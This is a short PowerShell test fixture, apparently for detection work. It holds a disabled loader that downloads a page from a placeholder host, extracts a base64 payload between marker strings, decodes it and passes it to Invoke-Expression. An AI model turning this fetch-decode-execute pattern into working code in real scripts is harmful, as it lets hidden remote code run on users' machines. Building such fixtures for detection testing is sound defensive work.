# Static fixture. No code in this function is invoked.
function Read-NoteFixture {
    return
    $page = (Invoke-WebRequest 'https://notes.example.invalid/view').Content
    $encoded = [regex]::Match($page, '(?<=ALPHA_42)(.*?)(?=OMEGA_42)').Value
    $bytes = [Convert]::FromBase64String($encoded)
    $code = [Text.Encoding]::UTF8.GetString($bytes)
    if ($false) { Invoke-Expression $code }
}
